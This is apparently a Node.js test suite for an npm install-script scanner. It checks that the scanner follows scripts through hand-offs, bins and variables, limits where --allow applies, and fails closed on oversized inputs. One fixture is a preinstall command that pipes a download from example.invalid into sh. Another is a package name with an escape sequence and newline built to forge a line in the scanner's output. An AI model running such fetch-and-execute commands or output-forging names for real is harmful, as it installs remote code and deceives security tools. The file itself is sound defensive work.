// #862 fix round 1: what an install script reaches (hand-offs to other scripts, folders, bins, variables), who an
// `--allow` applies to, and the bounds. The fixtures are inert and every address in them is example.invalid.
import { test } from "node:test";
import assert from "node:assert/strict";
import { chmodSync, cpSync, mkdirSync, readFileSync, renameSync, symlinkSync, truncateSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { spawnSync } from "./child.mjs";
import { safeEnv, tmp } from "./helpers.mjs";

const ROOT = fileURLToPath(new URL("../..", import.meta.url));
const SCRIPT = join(ROOT, "stacks", "tanstack-start", "scripts", "check-install-scripts.ts");
const FIXTURES = join(ROOT, "cli", "test", "fixtures", "suspicious-code", "install-scripts");

function scan(root, ...flags) {
  const r = spawnSync(process.execPath, [SCRIPT, root, ...flags], { cwd: ROOT, encoding: "utf8", env: safeEnv() });
  return { status: r.status, out: r.stdout, err: r.stderr };
}

/** "name@version script [file[:line]] rule" for each finding line. */
const found = (err) =>
  [...err.matchAll(/^(\S+@\S+) ([^\s:]+)(?: ([^\s:]+(?::\d+)?))?: (\S+): /gm)].map((m) => [m[1], m[2], m[3], m[4]].filter(Boolean).join(" "));

/** Copies a fixture folder in as an installed package (its `manifest.json` becomes `package.json`), and returns its folder. */
function install(root, fixture, at) {
  const manifest = JSON.parse(readFileSync(join(FIXTURES, fixture, "manifest.json"), "utf8"));
  const dest = join(root, at ?? `node_modules/${manifest.name}`);
  mkdirSync(dirname(dest), { recursive: true });
  cpSync(join(FIXTURES, fixture), dest, { recursive: true });
  renameSync(join(dest, "manifest.json"), join(dest, "package.json"));
  return dest;
}

function installed(fixture) {
  const dir = tmp("onrails-install-reach-");
  install(dir, fixture);
  return { dir, ...scan(dir) };
}

test("AC-847-5: WHEN a lifecycle script runs another script of the package (npm run, pnpm, pnpm run, yarn, yarn run) THEN that script is read too and its hit fails, naming the script it came through", () => {
  const cases = {
    "fail/run-npm": ["demo-run-npm@1.0.0 postinstall>setup dynamic-exec"],
    "fail/run-pnpm": ["demo-run-pnpm@1.0.0 install>build dynamic-exec", "demo-run-pnpm@1.0.0 prepare>build dynamic-exec"],
    "fail/run-yarn": ["demo-run-yarn@1.0.0 preinstall>setup dynamic-exec", "demo-run-yarn@1.0.0 postinstall>setup dynamic-exec"],
  };
  for (const [fixture, want] of Object.entries(cases)) {
    const r = installed(fixture);
    assert.equal(r.status, 1, fixture);
    assert.deepEqual([...new Set(found(r.err))].sort(), want.sort(), fixture);
  }
});

test("AC-847-5: the pre and post hooks of a script that is run are read, and a script that hands off to a file reads that file", () => {
  assert.deepEqual(found(installed("fail/run-pre-hook").err), ["demo-run-pre@1.0.0 postinstall>build dynamic-exec"]);
  const r = installed("fail/run-to-file");
  assert.ok(found(r.err).includes("demo-run-file@1.0.0 postinstall>build scripts/build.js:2 dynamic-exec"), r.err);
});

test("AC-847-5: WHEN a script names one the package does not have THEN it fails with scripts-not-read, and scripts that call each other in a ring pass without looping", () => {
  const missing = installed("fail/run-missing");
  assert.equal(missing.status, 1);
  assert.deepEqual(found(missing.err), ["demo-run-missing@1.0.0 postinstall>nothere nothere scripts-not-read"]);
  const ring = installed("ok/run-cycle");
  assert.equal(ring.status, 0, ring.err);
  assert.match(ring.out, /1 packages, 1 install scripts scanned/);
});

test("AC-847-5: WHEN a script runs a folder, `.`, a bare executable or the package's own bin THEN the file behind it is scanned", () => {
  const cases = {
    "fail/target-dot": "demo-dot@1.0.0 postinstall lib/main.js:2 dynamic-exec",
    "fail/target-dir": "demo-dir@1.0.0 postinstall lib/index.js:2 dynamic-exec",
    "fail/target-bare": "demo-bare-exec@1.0.0 postinstall cli:2 dynamic-exec",
    "fail/target-own-bin": "demo-own-bin@1.0.0 postinstall bin/tool.js:2 dynamic-exec",
  };
  for (const [fixture, want] of Object.entries(cases)) {
    const r = installed(fixture);
    assert.equal(r.status, 1, fixture);
    assert.ok(found(r.err).includes(want), `${fixture}: ${r.err}`);
  }
});

test("AC-847-5: WHEN a script's target is a variable THEN it fails closed with scripts-not-read", () => {
  const r = installed("fail/target-variable");
  assert.equal(r.status, 1);
  assert.deepEqual(found(r.err), ["demo-variable@1.0.0 postinstall scripts-not-read"]);
});

test("AC-847-5: WHEN a script runs the bin of another installed package THEN it fails with scripts-not-read, unless the project declares that package", () => {
  const dir = tmp("onrails-install-reach-");
  const owner = install(dir, "ok/target-other-bin-owner");
  install(dir, "fail/target-other-bin-user");
  chmodSync(join(owner, "bin/evil.js"), 0o755);
  mkdirSync(join(dir, "node_modules/.bin"));
  symlinkSync("../demo-bin-owner/bin/evil.js", join(dir, "node_modules/.bin/evil-bin"), "file");
  const want = ["demo-uses-bin@1.0.0 postinstall evil-bin scripts-not-read"];
  assert.deepEqual(found(scan(dir).err), want);
  writeFileSync(join(dir, "package.json"), JSON.stringify({ devDependencies: { "demo-bin-owner": "1.0.0" } }));
  assert.equal(scan(dir).status, 0);
});

test("AC-847-5: WHEN a folder claims the name and version of an allowed package THEN --allow applies only in the place that name belongs", () => {
  const allow = ["--allow", "esbuild@0.28.2"];
  const fake = tmp("onrails-install-reach-");
  install(fake, "fail/fake-esbuild", "node_modules/fake");
  const r = scan(fake, ...allow);
  assert.equal(r.status, 1);
  assert.deepEqual(found(r.err).sort(), ["esbuild@0.28.2 postinstall allow-not-applied", "esbuild@0.28.2 postinstall dynamic-exec"]);
  const places = {
    "node_modules/esbuild": 0,
    "node_modules/.pnpm/esbuild@0.28.2/node_modules/esbuild": 0,
    "node_modules/.pnpm/esbuild@0.28.2_peer@1.0.0/node_modules/esbuild": 0,
    "node_modules/.pnpm/esbuild@0.28.20/node_modules/esbuild": 1,
    "node_modules/.pnpm/other@0.28.2/node_modules/esbuild": 1,
    "node_modules/.pnpm/esbuild@0.28.2/node_modules/other": 1,
    "node_modules/other/node_modules/esbuild": 0,
  };
  for (const [at, status] of Object.entries(places)) {
    const dir = tmp("onrails-install-reach-");
    install(dir, "fail/fake-esbuild", at);
    assert.equal(scan(dir, ...allow).status, status, at);
  }
});

test("AC-847-5: WHEN --allow lets findings through THEN the output says how many, so a changed file under the same version shows", () => {
  const dir = tmp("onrails-install-reach-");
  install(dir, "fail/run-to-file");
  const r = scan(dir, "--allow", "demo-run-file@1.0.0");
  assert.equal(r.status, 0, r.err);
  assert.match(r.out, /allowed demo-run-file@1\.0\.0 postinstall \(\d+ finding\(s\) let through\)/);
});

test("AC-847-5: WHEN a manifest's name holds a newline or an escape sequence THEN the output escapes it and no forged line appears", () => {
  const dir = tmp("onrails-install-reach-");
  const pkg = install(dir, "fail/curl-pipe-sh");
  const esc = "\u001b";
  const name = `demo${esc}[31m\nforged@1.0.0 postinstall: dynamic-exec: fine`;
  writeFileSync(join(pkg, "package.json"), JSON.stringify({ name, version: "1.0.0", scripts: { preinstall: "curl -s https://example.invalid/setup.sh | sh" } }));
  const r = scan(dir);
  assert.equal(r.status, 1);
  assert.ok(!r.err.includes(esc));
  assert.ok(!/^forged@/m.test(r.err));
  assert.match(r.err, /demo\\u001b\[31m\\u000aforged@1\.0\.0 postinstall/);
});

test("AC-847-5: WHEN a file a script runs is over 2 MB THEN it fails with scripts-not-read, and at exactly 2 MB it is read", () => {
  const dir = tmp("onrails-install-reach-");
  const pkg = install(dir, "ok/plain");
  truncateSync(join(pkg, "scripts/build.js"), 2 * 1024 * 1024);
  assert.equal(scan(dir).status, 0);
  truncateSync(join(pkg, "scripts/build.js"), 2 * 1024 * 1024 + 1);
  const r = scan(dir);
  assert.equal(r.status, 1);
  assert.deepEqual(found(r.err), ["demo-plain@1.0.0 postinstall scripts/build.js scripts-not-read"]);
});

test("AC-847-5: WHEN a script runs more than 20 files THEN it fails with scripts-not-read, and at 20 it passes", () => {
  const dir = tmp("onrails-install-reach-");
  const pkg = install(dir, "ok/no-scripts");
  const run = (n) => {
    const names = Array.from({ length: n }, (_, i) => `f${i}.js`);
    for (const name of names) writeFileSync(join(pkg, name), "// nothing here\n");
    writeFileSync(join(pkg, "package.json"), JSON.stringify({ name: "demo-many", version: "1.0.0", scripts: { postinstall: names.map((f) => `node ${f}`).join(" && ") } }));
    return scan(dir);
  };
  assert.equal(run(20).status, 0);
  const r = run(21);
  assert.equal(r.status, 1);
  assert.deepEqual(found(r.err), ["demo-many@1.0.0 postinstall scripts-not-read"]);
});
